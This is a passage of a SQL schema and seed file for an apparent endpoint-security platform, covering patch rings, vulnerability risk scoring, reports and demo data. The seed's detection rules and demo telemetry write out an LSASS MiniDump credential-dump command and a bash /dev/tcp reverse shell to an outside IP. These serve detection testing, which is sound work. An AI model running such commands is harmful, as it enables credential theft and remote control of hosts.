  tenant_id     uuid not null references tenant(id) on delete cascade,
  patch_id      uuid not null references patch(id) on delete cascade,
  ring_id       uuid references patch_ring(id) on delete set null,
  window_id     uuid references maintenance_window(id) on delete set null,
  state         ring_state not null default 'pending',
  -- PTM-BR-02: emergency deployment outside a window is explicit and audited
  emergency     boolean not null default false,
  emergency_reason text,
  approved_by   uuid references principal(id),
  approved_at   timestamptz,
  started_at    timestamptz,
  completed_at  timestamptz,
  halted_at     timestamptz,
  halt_reason   text,
  targets       integer not null default 0,
  succeeded     integer not null default 0,
  failed        integer not null default 0,
  created_by    uuid references principal(id),
  created_at    timestamptz not null default now()
);
create index patch_deploy_state on patch_deployment (tenant_id, state);

create table patch_status (
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid not null references host(id) on delete cascade,
  patch_id    uuid not null references patch(id) on delete cascade,
  deployment_id uuid references patch_deployment(id) on delete set null,
  state       patch_state not null default 'available',
  detected_at timestamptz not null default now(),
  installed_at timestamptz,
  failed_at   timestamptz,
  error_code  text,
  reboot_pending boolean not null default false,
  reboot_deferrals integer not null default 0,
  reboot_deadline timestamptz,
  primary key (tenant_id, host_id, patch_id)
);
create index patch_status_state on patch_status (tenant_id, state);
create index patch_status_host on patch_status (host_id, state);

-- ==========================================================================
-- VULNERABILITY MANAGEMENT
-- ==========================================================================
create table vulnerability (
  cve_id        text primary key,
  title         text not null,
  description   text,
  cvss_score    numeric(3,1) check (cvss_score between 0 and 10),
  cvss_vector   text,
  published_on  date,
  -- VLM-BR-01: prioritisation combines CVSS, exploit, criticality and exposure
  exploit_available boolean not null default false,
  exploit_in_wild   boolean not null default false,
  epss_score    numeric(5,4),
  cisa_kev      boolean not null default false,
  fixed_by      text[] not null default '{}',
  references_   text[] not null default '{}'
);
create index vuln_exploit_idx on vulnerability (exploit_in_wild, cvss_score desc);

create table asset_criticality (
  host_id     uuid primary key references host(id) on delete cascade,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  tier        smallint not null default 3 check (tier between 1 and 4),
  internet_facing boolean not null default false,
  handles_pii boolean not null default false,
  business_unit text,
  owner_id    uuid references principal(id)
);

create table vuln_finding (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  host_id       uuid not null references host(id) on delete cascade,
  cve_id        text not null references vulnerability(cve_id),
  package_name  text,
  installed_version text,
  fixed_version text,
  -- computed at assessment time by vuln_risk_score()
  risk_score    smallint not null default 0 check (risk_score between 0 and 100),
  state         finding_state not null default 'open',
  first_seen    timestamptz not null default now(),
  last_seen     timestamptz not null default now(),
  resolved_at   timestamptz,
  -- VLM-BR-02: closure requires evidence
  resolution_evidence text,
  resolved_by   uuid references principal(id),
  unique (tenant_id, host_id, cve_id, package_name)
);
create index vuln_finding_risk on vuln_finding (tenant_id, risk_score desc)
  where state = 'open';
create index vuln_finding_host on vuln_finding (host_id, state);

-- VLM-BR-03: risk acceptance requires owner, justification and expiry
create table vuln_acceptance (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  finding_id    uuid references vuln_finding(id) on delete cascade,
  cve_id        text,
  scope_kind    text not null default 'finding'
                check (scope_kind in ('finding','host','tenant')),
  justification text not null,
  owner_id      uuid not null references principal(id),
  approved_by   uuid references principal(id),
  expires_on    date not null,
  created_at    timestamptz not null default now(),
  revoked_at    timestamptz
);
create index vuln_accept_active on vuln_acceptance (tenant_id, expires_on)
  where revoked_at is null;

create table sbom_component (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid not null references host(id) on delete cascade,
  name        text not null,
  version     text not null,
  purl        text,
  license     text,
  supplier    text,
  detected_at timestamptz not null default now(),
  unique (tenant_id, host_id, name, version)
);
create index sbom_name_idx on sbom_component (tenant_id, name);

-- ==========================================================================
-- REPORTING
-- ==========================================================================
create table report_template (
  key         text primary key,
  name        text not null,
  category    text not null,
  audience    text not null,
  framework   text,
  description text,
  -- RPT-BR-01: one documented definition per metric, shared by all consumers
  sections    jsonb not null default '[]',
  builtin     boolean not null default true
);

create table report_schedule (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  template_key text not null references report_template(key),
  name        text not null,
  cron        text not null,
  format      text not null default 'pdf' check (format in ('pdf','csv','json','parquet')),
  recipients  text[] not null default '{}',
  -- RPT-BR-05: rendered with RECIPIENT permissions, not the creator's
  recipient_principals uuid[] not null default '{}',
  params      jsonb not null default '{}',
  enabled     boolean not null default true,
  last_run_at timestamptz,
  next_run_at timestamptz,
  created_by  uuid references principal(id),
  created_at  timestamptz not null default now()
);

create table report_run (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  template_key text not null references report_template(key),
  schedule_id  uuid references report_schedule(id) on delete set null,
  period_start timestamptz not null,
  period_end   timestamptz not null,
  format       text not null,
  -- RPT-BR-03: reproducible — same period yields the same content hash
  content_hash text,
  storage_ref  text,
  row_count    integer,
  generated_by uuid references principal(id),
  generated_at timestamptz not null default now(),
  duration_ms  integer,
  data_gaps    jsonb not null default '[]'
);
create index report_run_time on report_run (tenant_id, generated_at desc);

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['patch_ring','maintenance_window','patch_deployment','patch_status',
                     'asset_criticality','vuln_finding','vuln_acceptance','sbom_component',
                     'report_schedule','report_run'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

alter table patch_ring_member enable row level security;
drop policy if exists tenant_isolation on patch_ring_member;
create policy tenant_isolation on patch_ring_member
  using (is_service_role() or exists (
    select 1 from patch_ring r where r.id = patch_ring_member.ring_id
      and r.tenant_id = current_tenant()))
  with check (is_service_role() or exists (
    select 1 from patch_ring r where r.id = patch_ring_member.ring_id
      and r.tenant_id = current_tenant()));

do $$
declare t text;
begin
  foreach t in array array['patch','vulnerability','report_template'] loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists ref_read on %I', t);
    execute format('create policy ref_read on %I for select using (true)', t);
    execute format('drop policy if exists ref_write on %I', t);
    execute format($f$create policy ref_write on %I for all
      using (is_service_role()) with check (is_service_role())$f$, t);
  end loop;
end $$;

-- ==========================================================================
-- FUNCTIONS
-- ==========================================================================

/**
 * VLM-BR-01: risk is exploitability and exposure, not CVSS alone.
 * A 9.8 on an isolated tier-4 box ranks below a 7.5 with a public exploit on an
 * internet-facing tier-1 asset — which is how remediation effort should be spent.
 */
create or replace function vuln_risk_score(
  p_cvss numeric, p_exploit_available boolean, p_exploit_in_wild boolean,
  p_kev boolean, p_tier smallint, p_internet_facing boolean, p_pii boolean)
returns smallint language sql immutable as $$
  select least(100, greatest(0, round(
      coalesce(p_cvss,0) * 6.0                                    -- 0..60 base
    + case when p_exploit_in_wild then 25
           when p_exploit_available then 12 else 0 end            -- weaponisation
    + case when p_kev then 10 else 0 end                          -- known exploited
    + case coalesce(p_tier,3) when 1 then 12 when 2 then 8
                              when 3 then 3 else 0 end            -- asset value
    + case when p_internet_facing then 10 else 0 end              -- exposure
    + case when p_pii then 5 else 0 end                           -- data at stake
  )))::smallint;
$$;

/** Recompute risk for every open finding in a tenant. */
create or replace function vuln_rescore(p_tenant uuid)
returns integer language plpgsql as $$
declare n integer;
begin
  update vuln_finding f
     set risk_score = vuln_risk_score(v.cvss_score, v.exploit_available,
           v.exploit_in_wild, v.cisa_kev,
           coalesce((select a.tier from asset_criticality a where a.host_id = f.host_id), 3)::smallint,
           coalesce((select a.internet_facing from asset_criticality a where a.host_id = f.host_id), false),
           coalesce((select a.handles_pii from asset_criticality a where a.host_id = f.host_id), false)),
         last_seen = now()
    from vulnerability v
   where f.cve_id = v.cve_id and f.tenant_id = p_tenant and f.state = 'open';
  get diagnostics n = row_count;
  return n;
end $$;

/** VLM-FR-03: which patch resolves which findings. One action, many closures. */
create or replace function vuln_remediation_plan(p_tenant uuid)
returns table (patch_vendor_id text, patch_title text, severity patch_severity,
               fixes integer, hosts integer, max_risk smallint, cves text[])
language sql stable as $$
  select p.vendor_id, p.title, p.severity,
         count(distinct f.id)::int, count(distinct f.host_id)::int,
         max(f.risk_score), array_agg(distinct f.cve_id)
    from vuln_finding f
    join vulnerability v on v.cve_id = f.cve_id
    join patch p on p.cves && array[f.cve_id]
   where f.tenant_id = p_tenant and f.state = 'open'
   group by p.vendor_id, p.title, p.severity
   order by max(f.risk_score) desc, count(distinct f.id) desc;
$$;

/** PTM-BR-03: halt a ring automatically when failures exceed the threshold. */
create or replace function patch_check_halt(p_deployment uuid)
returns table (halted boolean, failure_pct numeric, threshold numeric)
language plpgsql as $$
declare d record; r record; pct numeric;
begin
  select * into d from patch_deployment where id = p_deployment;
  if d is null then return; end if;
  select * into r from patch_ring where id = d.ring_id;

  pct := case when d.targets = 0 then 0
              else round(100.0 * d.failed / d.targets, 2) end;

  if r.id is not null and pct > r.halt_failure_pct and d.state = 'deploying' then
    update patch_deployment
       set state = 'halted', halted_at = now(),
           halt_reason = format('failure rate %s%% exceeded ring threshold %s%%',
                                pct, r.halt_failure_pct)
     where id = p_deployment;
    return query select true, pct, r.halt_failure_pct;
  else
    return query select false, pct, coalesce(r.halt_failure_pct, 0::numeric);
  end if;
end $$;

/** PTM-BR-02: is a moment inside a maintenance window? */
create or replace function in_maintenance_window(p_window uuid, p_at timestamptz default now())
returns boolean language plpgsql stable as $$
declare w record; local_ts timestamp; dow smallint; t time;
begin
  select * into w from maintenance_window where id = p_window;
  if w is null then return false; end if;
  local_ts := p_at at time zone w.timezone;
  dow := extract(dow from local_ts)::smallint;
  t := local_ts::time;
  if not (dow = any(w.days)) then
    -- a window crossing midnight also covers the early hours of the next day
    if w.end_time < w.start_time and t < w.end_time
       and ((dow + 6) % 7) = any(w.days) then
      return true;
    end if;
    return false;
  end if;
  if w.end_time < w.start_time then
    return t >= w.start_time or t < w.end_time;   -- crosses midnight
  end if;
  return t >= w.start_time and t < w.end_time;
end $$;

/** Patch SLA attainment. Critical within 7 days per the specification. */
create or replace function patch_sla(p_tenant uuid, p_days integer default 7)
returns table (severity patch_severity, total integer, within_sla integer,
               breached integer, attainment_pct numeric)
language sql stable as $$
  select p.severity,
         count(*)::int,
         count(*) filter (where ps.state = 'installed'
           and ps.installed_at <= p.released_on + (p_days || ' days')::interval)::int,
         count(*) filter (where ps.state <> 'installed'
           and p.released_on < current_date - p_days)::int,
         round(100.0 * count(*) filter (where ps.state = 'installed'
           and ps.installed_at <= p.released_on + (p_days || ' days')::interval)
           / nullif(count(*), 0), 1)
    from patch_status ps join patch p on p.id = ps.patch_id
   where ps.tenant_id = p_tenant
   group by p.severity order by p.severity desc;
$$;

/** Sweep lapsed risk acceptances; VLM-BR-03. */
create or replace function vuln_expire_acceptances(p_tenant uuid)
returns integer language plpgsql as $$
declare n integer;
begin
  update vuln_acceptance set revoked_at = now()
   where tenant_id = p_tenant and revoked_at is null and expires_on < current_date;
  get diagnostics n = row_count;
  update vuln_finding f set state = 'open'
    from vuln_acceptance a
   where a.finding_id = f.id and a.revoked_at is not null
     and f.state = 'accepted' and f.tenant_id = p_tenant;
  return n;
end $$;

create or replace view v_vuln_finding as
select f.*, v.title, v.cvss_score, v.exploit_in_wild, v.cisa_kev, v.fixed_by,
       h.hostname, h.os_family, coalesce(a.tier,3) as asset_tier,
       coalesce(a.internet_facing,false) as internet_facing,
       exists (select 1 from vuln_acceptance ac
                where ac.finding_id = f.id and ac.revoked_at is null
                  and ac.expires_on >= current_date) as risk_accepted
  from vuln_finding f
  join vulnerability v on v.cve_id = f.cve_id
  join host h on h.id = f.host_id
  left join asset_criticality a on a.host_id = f.host_id;

create or replace view v_patch_compliance as
select ps.tenant_id, h.hostname, h.os_family, p.vendor_id, p.title, p.severity,
       p.released_on, ps.state, ps.installed_at, ps.reboot_pending,
       ps.reboot_deferrals, ps.reboot_deadline,
       (current_date - p.released_on) as age_days,
       (ps.state <> 'installed' and p.severity = 'critical'
        and p.released_on < current_date - 7) as sla_breached
  from patch_status ps
  join patch p on p.id = ps.patch_id
  join host h on h.id = ps.host_id;

```


## `20260729001000_posture_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 1000 PHASE 2 SEED
-- Permissions, patches, CVEs, EDR rules, report templates, demo wiring.
-- ============================================================================
set search_path = citadel, public;

-- ------------------------------------------------------------ permissions --
insert into permission (key, category, description, risk) values
 ('edr.view','detection','View detections and telemetry','normal'),
 ('edr.hunt','detection','Run telemetry searches','normal'),
 ('edr.rule.write','detection','Create and edit detection rules','sensitive'),
 ('edr.respond.kill','detection','Kill a remote process','sensitive'),
 ('edr.respond.isolate','detection','Isolate or release a host','sensitive'),
 ('edr.shell','detection','Open a remote shell','critical'),
 ('edr.evidence.export','detection','Export collected evidence','sensitive'),
 ('edr.evidence.delete','detection','Delete collected evidence','critical'),
 ('patch.view','posture','View patch status and catalogue','normal'),
 ('patch.approve','posture','Approve a patch for deployment','sensitive'),
 ('patch.deploy','posture','Deploy an approved patch','sensitive'),
 ('patch.emergency','posture','Deploy outside a maintenance window','critical'),
 ('patch.rollback','posture','Roll back a deployed patch','critical'),
 ('patch.ring.write','posture','Modify ring membership','sensitive'),
 ('vuln.view','posture','View vulnerability findings','normal'),
 ('vuln.scan.trigger','posture','Trigger an assessment','normal'),
 ('vuln.accept_risk','posture','Record an accepted risk','critical'),
 ('vuln.close','posture','Close a finding with evidence','sensitive'),
 ('report.view','platform','View and run reports','normal'),
 ('report.schedule','platform','Create scheduled reports','normal'),
 ('report.export','platform','Export report data','sensitive'),
 ('report.template.write','platform','Create or edit templates','sensitive')
on conflict (key) do nothing;

-- ------------------------------------------------------- report templates --
insert into report_template (key, name, category, audience, framework, description, sections) values
 ('iso27001-a9','ISO 27001 Annex A.9 Access Control','compliance','auditor','ISO 27001',
  'Access control evidence for A.5.15 through A.8.5',
  '["access_reviews","privileged_accounts","mfa_coverage","denied_attempts"]'),
 ('soc2-cc6','SOC 2 CC6 Logical Access','compliance','auditor','SOC 2',
  'Logical access controls and monitoring evidence',
  '["rbac_matrix","access_grants","permission_denials","session_log"]'),
 ('dpdp-processing','DPDP Act Processing Record','compliance','auditor','DPDP 2023',
  'Section 30 processing record derived from the audit ledger',
  '["processing_activities","consent_records","breach_timeline","data_principals"]'),
 ('patch-sla','Patch SLA Attainment','operations','manager',null,
  'Patch compliance against severity SLA targets',
  '["sla_by_severity","overdue_criticals","ring_progress","reboot_pending"]'),
 ('vuln-register','Vulnerability Register','operations','manager',null,
  'Risk-ranked open findings with remediation paths',
  '["top_risks","by_asset_tier","remediation_plan","accepted_risks"]'),
 ('exec-posture','Executive Security Posture','executive','executive',null,
  'One-page monthly summary for the board',
  '["coverage","threats_blocked","open_risks","trend"]'),
 ('edr-activity','Detection & Response Activity','operations','analyst',null,
  'Detections, MTTD, MTTR and response outcomes',
  '["detections_by_tactic","mttd_mttr","top_hosts","response_actions"]')
on conflict (key) do nothing;

-- ----------------------------------------------------------------- patches --
insert into patch (vendor_id, title, vendor, product, os_family, severity, cves,
                   released_on, requires_reboot, rollback_supported, size_bytes) values
 ('KB5034441','Windows Security Update — LSASS hardening','Microsoft','Windows Server',
  '{windows}','critical','{CVE-2026-21385,CVE-2026-21391}','2026-07-09',true,true,542000000),
 ('KB5034122','Windows Cumulative Update','Microsoft','Windows Server',
  '{windows}','important','{CVE-2026-20653}','2026-07-09',true,true,1240000000),
 ('KB5033375','.NET Framework Security Update','Microsoft','.NET',
  '{windows}','important','{CVE-2026-21311}','2026-06-11',false,true,89000000),
 ('USN-6584-1','Linux kernel vulnerabilities','Canonical','Ubuntu 24.04',
  '{linux}','critical','{CVE-2026-0565,CVE-2026-0646}','2026-07-15',true,true,112000000),
 ('USN-6601-2','OpenSSL security update','Canonical','Ubuntu 24.04',
  '{linux}','important','{CVE-2026-0727}','2026-07-20',false,true,4100000),
 ('HT214081','macOS Sequoia 15.6 Security Update','Apple','macOS',
  '{macos}','critical','{CVE-2026-23214}','2026-07-22',true,false,2900000000)
on conflict (vendor_id, vendor) do nothing;

-- ------------------------------------------------------------ CVE catalogue --
insert into vulnerability (cve_id, title, cvss_score, published_on, exploit_available,
                           exploit_in_wild, epss_score, cisa_kev, fixed_by) values
 ('CVE-2026-21385','Windows LSASS credential disclosure',8.8,'2026-07-09',true,true,0.7420,true,'{KB5034441}'),
 ('CVE-2026-21391','Windows SMB remote code execution',9.8,'2026-07-09',true,false,0.3180,false,'{KB5034441}'),
 ('CVE-2026-20653','Windows kernel privilege escalation',7.8,'2026-07-09',false,false,0.0410,false,'{KB5034122}'),
 ('CVE-2026-21311','.NET deserialisation remote code execution',9.1,'2026-06-11',true,false,0.2260,false,'{KB5033375}'),
 ('CVE-2026-0565','Linux kernel use-after-free privilege escalation',7.8,'2026-07-15',true,true,0.6130,true,'{USN-6584-1}'),
 ('CVE-2026-0646','Linux netfilter out-of-bounds write',8.1,'2026-07-15',false,false,0.0890,false,'{USN-6584-1}'),
 ('CVE-2026-0727','OpenSSL denial of service',5.9,'2026-07-20',false,false,0.0120,false,'{USN-6601-2}'),
 ('CVE-2026-23214','macOS WebKit arbitrary code execution',8.8,'2026-07-22',true,false,0.1940,false,'{HT214081}'),
 ('CVE-2025-44487','HTTP/2 rapid reset denial of service',7.5,'2025-10-10',true,true,0.9410,true,'{}')
on conflict (cve_id) do nothing;

-- ============================================================================
-- DEMO WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; p_ravi uuid;
  h1 uuid; h2 uuid; h3 uuid; h4 uuid; h5 uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid; ar_audit uuid;
  r_test uuid; r_pilot uuid; r_broad uuid;
  w_night uuid;
  p_lsass uuid; p_cumul uuid; p_kernel uuid; p_ssl uuid; p_mac uuid;
  d_lsass uuid;
  rule_mimi uuid; rule_lolbin uuid; rule_revshell uuid; rule_tcc uuid;
  det1 uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into p_ravi from principal where upn='ravi.menon@acme.co.in';
  select id into h1 from host where hostname='SRV-APP-01';
  select id into h2 from host where hostname='SRV-APP-02';
  select id into h3 from host where hostname='SRV-APP-03';
  select id into h4 from host where hostname='LNX-CAD-01';
  select id into h5 from host where hostname='MAC-BUILD-01';
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';
  select id into ar_audit from admin_role where tenant_id=t_acme and name='Auditor';
  select id into p_lsass  from patch where vendor_id='KB5034441';
  select id into p_cumul  from patch where vendor_id='KB5034122';
  select id into p_kernel from patch where vendor_id='USN-6584-1';
  select id into p_ssl    from patch where vendor_id='USN-6601-2';
  select id into p_mac    from patch where vendor_id='HT214081';

  -- Super Admin gets everything new
  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission
     where key like 'edr.%' or key like 'patch.%' or key like 'vuln.%'
        or key like 'report.%'
    on conflict do nothing;

  -- Security Officer: operational authority, but critical actions stay denied
  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'edr.view','allow'),(ar_sec,'edr.hunt','allow'),
    (ar_sec,'edr.rule.write','allow'),(ar_sec,'edr.respond.kill','allow'),
    (ar_sec,'edr.respond.isolate','allow'),(ar_sec,'edr.evidence.export','allow'),
    (ar_sec,'edr.shell','deny'),(ar_sec,'edr.evidence.delete','deny'),
    (ar_sec,'patch.view','allow'),(ar_sec,'patch.approve','allow'),
    (ar_sec,'patch.deploy','allow'),(ar_sec,'patch.ring.write','allow'),
    (ar_sec,'patch.emergency','deny'),(ar_sec,'patch.rollback','deny'),
    (ar_sec,'vuln.view','allow'),(ar_sec,'vuln.scan.trigger','allow'),
    (ar_sec,'vuln.close','allow'),(ar_sec,'vuln.accept_risk','deny'),
    (ar_sec,'report.view','allow'),(ar_sec,'report.schedule','allow'),
    (ar_sec,'report.export','allow'),
    (ar_l1,'edr.view','allow'),(ar_l1,'patch.view','allow'),
    (ar_l1,'vuln.view','allow'),(ar_l1,'report.view','allow'),
    (ar_audit,'report.view','allow'),(ar_audit,'report.export','allow'),
    (ar_audit,'vuln.view','allow'),(ar_audit,'patch.view','allow'),
    (ar_audit,'edr.view','allow')
    on conflict do nothing;

  -- ------------------------------------------------------------- rings ----
  insert into patch_ring (tenant_id,name,sequence,soak_hours,halt_failure_pct)
   values (t_acme,'Test',1,24,25.0) returning id into r_test;
  insert into patch_ring (tenant_id,name,sequence,soak_hours,halt_failure_pct)
   values (t_acme,'Pilot',2,48,10.0) returning id into r_pilot;
  insert into patch_ring (tenant_id,name,sequence,soak_hours,halt_failure_pct)
   values (t_acme,'Broad',3,24,5.0) returning id into r_broad;

  insert into patch_ring_member (ring_id,host_id) values
   (r_test,h4),(r_test,h5),
   (r_pilot,h3),
   (r_broad,h1),(r_broad,h2);

  insert into maintenance_window (tenant_id,name,days,start_time,end_time,timezone)
   values (t_acme,'Weeknight','{1,2,3,4}','22:00','02:00','Asia/Kolkata')
   returning id into w_night;
  insert into maintenance_window (tenant_id,name,days,start_time,end_time,timezone)
   values (t_acme,'Weekend','{0,6}','01:00','06:00','Asia/Kolkata');

  -- --------------------------------------------------------- patch status --
  insert into patch_status (tenant_id,host_id,patch_id,state,detected_at,installed_at,reboot_pending) values
   (t_acme,h1,p_lsass,'available', now()-interval '20 days',null,false),
   (t_acme,h2,p_lsass,'available', now()-interval '20 days',null,false),
   (t_acme,h3,p_lsass,'available', now()-interval '20 days',null,false),
   (t_acme,h1,p_cumul,'installed', now()-interval '20 days', now()-interval '12 days',false),
   (t_acme,h2,p_cumul,'installed', now()-interval '20 days', now()-interval '12 days',false),
   (t_acme,h3,p_cumul,'failed',    now()-interval '20 days',null,false),
   (t_acme,h4,p_kernel,'installed',now()-interval '14 days', now()-interval '10 days',false),
   (t_acme,h4,p_ssl,'available',   now()-interval '9 days', null,false),
   (t_acme,h5,p_mac,'available',   now()-interval '7 days', null,false);

  update patch_status set error_code='0x800f0922', failed_at=now()-interval '11 days'
   where host_id=h3 and patch_id=p_cumul;

  -- deployment with a genuine failure rate, so the halt check has work
  insert into patch_deployment (tenant_id,patch_id,ring_id,window_id,state,
                                approved_by,approved_at,started_at,targets,succeeded,failed,created_by)
   values (t_acme,p_lsass,r_pilot,w_night,'deploying',p_ravi,now()-interval '2 days',
           now()-interval '1 day',10,7,3,p_ravi)
   returning id into d_lsass;

  -- ------------------------------------------------------ asset criticality --
  insert into asset_criticality (host_id,tenant_id,tier,internet_facing,handles_pii,business_unit) values
   (h1,t_acme,1,true,true,'Finance'),
   (h2,t_acme,1,false,true,'Finance'),
   (h3,t_acme,2,true,false,'Sales'),
   (h4,t_acme,3,false,false,'Design'),
   (h5,t_acme,4,false,false,'Engineering');

  -- ------------------------------------------------------- vuln findings ---
  insert into vuln_finding (tenant_id,host_id,cve_id,package_name,installed_version,fixed_version) values
   (t_acme,h1,'CVE-2026-21385','windows-lsass','10.0.26100.1','10.0.26100.2'),
   (t_acme,h1,'CVE-2026-21391','windows-smb','10.0.26100.1','10.0.26100.2'),
   (t_acme,h2,'CVE-2026-21385','windows-lsass','10.0.26100.1','10.0.26100.2'),
   (t_acme,h3,'CVE-2026-21385','windows-lsass','10.0.20348.4','10.0.20348.5'),
   (t_acme,h3,'CVE-2026-20653','windows-kernel','10.0.20348.4','10.0.20348.5'),
   (t_acme,h3,'CVE-2026-21311','dotnet-framework','4.8.1','4.8.2'),
   (t_acme,h4,'CVE-2026-0727','openssl','3.0.13','3.0.14'),
   (t_acme,h5,'CVE-2026-23214','webkit','19613.2.7','19613.3.1'),
   (t_acme,h1,'CVE-2025-44487','nginx','1.24.0','1.25.3');

  perform vuln_rescore(t_acme);

  -- one already-lapsed acceptance for the sweep to find
  insert into vuln_acceptance (tenant_id,finding_id,cve_id,justification,owner_id,
                               approved_by,expires_on)
   select t_acme, f.id, f.cve_id,
     'Compensating control: WAF rule blocks the vector — CHG-3301',
     p_ravi, p_ravi, current_date - 3
    from vuln_finding f where f.tenant_id=t_acme and f.cve_id='CVE-2025-44487';
  update vuln_finding set state='accepted'
   where tenant_id=t_acme and cve_id='CVE-2025-44487';

  -- --------------------------------------------------------------- SBOM ----
  insert into sbom_component (tenant_id,host_id,name,version,purl,license) values
   (t_acme,h4,'openssl','3.0.13','pkg:deb/ubuntu/openssl@3.0.13','Apache-2.0'),
   (t_acme,h4,'nginx','1.24.0','pkg:deb/ubuntu/nginx@1.24.0','BSD-2-Clause'),
   (t_acme,h4,'python3','3.12.3','pkg:deb/ubuntu/python3@3.12.3','PSF-2.0'),
   (t_acme,h1,'nginx','1.24.0','pkg:generic/nginx@1.24.0','BSD-2-Clause'),
   (t_acme,h5,'webkit','19613.2.7','pkg:generic/webkit@19613.2.7','LGPL-2.1');

  -- ----------------------------------------------------------- EDR rules ---
  insert into edr_rule (tenant_id,name,description,severity,os_family,expression,mitre,
                        state,backtested_at,backtest_hits,backtest_window_days,created_by)
   values (t_acme,'LSASS credential dump via comsvcs',
     'rundll32 invoking comsvcs MiniDump against lsass — classic credential theft',
     'critical','{windows}',
     '{"all":[{"field":"process_name","op":"eq","value":"rundll32.exe"},
              {"field":"command_line","op":"contains","value":"MiniDump"}]}'::jsonb,
     '{T1003.001}','enabled', now()-interval '2 days', 0, 7, p_ravi)
   returning id into rule_mimi;

  insert into edr_rule (tenant_id,name,description,severity,os_family,expression,mitre,
                        state,created_by)
   values (t_acme,'Certutil LOLBin download',
     'certutil used to decode or fetch remote content',
     'high','{windows}',
     '{"all":[{"field":"process_name","op":"eq","value":"certutil.exe"},
              {"any":[{"field":"command_line","op":"contains","value":"-urlcache"},
                      {"field":"command_line","op":"contains","value":"-decode"}]}]}'::jsonb,
     '{T1140,T1105}','enabled', p_ravi)
   returning id into rule_lolbin;

  insert into edr_rule (tenant_id,name,description,severity,os_family,expression,mitre,
                        state,created_by)
   values (t_acme,'Linux reverse shell via bash tcp',
     'bash -i redirected to /dev/tcp — interactive reverse shell',
     'critical','{linux}',
     '{"all":[{"field":"command_line","op":"contains","value":"/dev/tcp/"}]}'::jsonb,
     '{T1059.004}','enabled', p_ravi)
   returning id into rule_revshell;

  insert into edr_rule (tenant_id,name,description,severity,os_family,expression,mitre,
                        state,created_by)
   values (t_acme,'macOS TCC database write',
     'Direct modification of the TCC privacy database',
     'critical','{macos}',
     '{"all":[{"field":"file_path","op":"contains","value":"TCC.db"}]}'::jsonb,
     '{T1548.006}','draft', p_ravi)
   returning id into rule_tcc;

  insert into edr_rule_version (rule_id,version,expression,severity,changed_by)
   select id, version, expression, severity, p_ravi from edr_rule where tenant_id=t_acme;

  -- ------------------------------------------------- telemetry + detection --
  perform telemetry_ensure_partition(current_date);
  perform telemetry_ingest(t_acme, h3, jsonb_build_array(
    jsonb_build_object('seq',1,'kind','process','process_name','explorer.exe',
      'process_pid',2100,'parent_name','userinit.exe','parent_pid',1800,
      'user_name','ACME\\priya'),
    jsonb_build_object('seq',2,'kind','process','process_name','winword.exe',
      'process_pid',4400,'parent_name','explorer.exe','parent_pid',2100,
      'command_line','winword.exe /n "Q3 Invoice.docx"','user_name','ACME\\priya'),
    jsonb_build_object('seq',3,'kind','process','process_name','rundll32.exe',
      'process_pid',7712,'parent_name','winword.exe','parent_pid',4400,
      'command_line','rundll32.exe comsvcs.dll,MiniDump 660 C:\\Windows\\Temp\\d.bin full',
      'user_name','ACME\\priya'),
    jsonb_build_object('seq',4,'kind','network','process_name','rundll32.exe',
      'process_pid',7712,'remote_ip','185.220.101.44','remote_port',443,
      'direction','outbound','payload',jsonb_build_object('bytes_out',284117,'bytes_in',1204))
  ));

  perform telemetry_ingest(t_acme, h4, jsonb_build_array(
    jsonb_build_object('seq',1,'kind','process','process_name','bash',
      'process_pid',9012,'parent_name','sshd','parent_pid',880,
      'command_line','bash -i >& /dev/tcp/45.155.205.233/4444 0>&1','user_name','deploy')
  ));

  perform edr_evaluate_rules(t_acme, now() - interval '1 hour');

  select id into det1 from edr_detection
   where tenant_id=t_acme and rule_id=rule_mimi limit 1;

  if det1 is not null then
    insert into edr_evidence (tenant_id,detection_id,host_id,kind,storage_ref,sha256,
                              size_bytes,collected_by,legal_hold)
     values (t_acme,det1,h3,'memory','s3://citadel-evidence/acme/det1/lsass.dmp',
             '9d1c4f8a2b3e5d7c1a0f6e8b4d2c9a7f3e5b1d8c6a4f2e0b9d7c5a3f1e8b6d4c',
             48291840,p_ravi,true);
    insert into edr_response (tenant_id,detection_id,host_id,action,target,
                              requested_by,state,completed_at)
     values (t_acme,det1,h3,'kill_process','7712',p_ravi,'succeeded',now()-interval '4 hours');
  end if;

  -- ------------------------------------------------------------- reports ---
  insert into report_schedule (tenant_id,template_key,name,cron,format,recipients,
                               recipient_principals,created_by,next_run_at)
   values (t_acme,'patch-sla','Monthly patch SLA','0 8 1 * *','pdf',
           '{ravi.menon@acme.co.in}', array[p_ravi], p_ravi, now()+interval '3 days'),
          (t_acme,'exec-posture','Executive monthly','0 9 1 * *','pdf',
           '{board@acme.co.in}', array[p_ravi], p_ravi, now()+interval '3 days');

  insert into report_run (tenant_id,template_key,period_start,period_end,format,
                          content_hash,storage_ref,row_count,generated_by,duration_ms)
   values (t_acme,'patch-sla', date_trunc('month',now()-interval '1 month'),
           date_trunc('month',now()),'pdf','sha256:4b8a1e93c7d5f2a0',
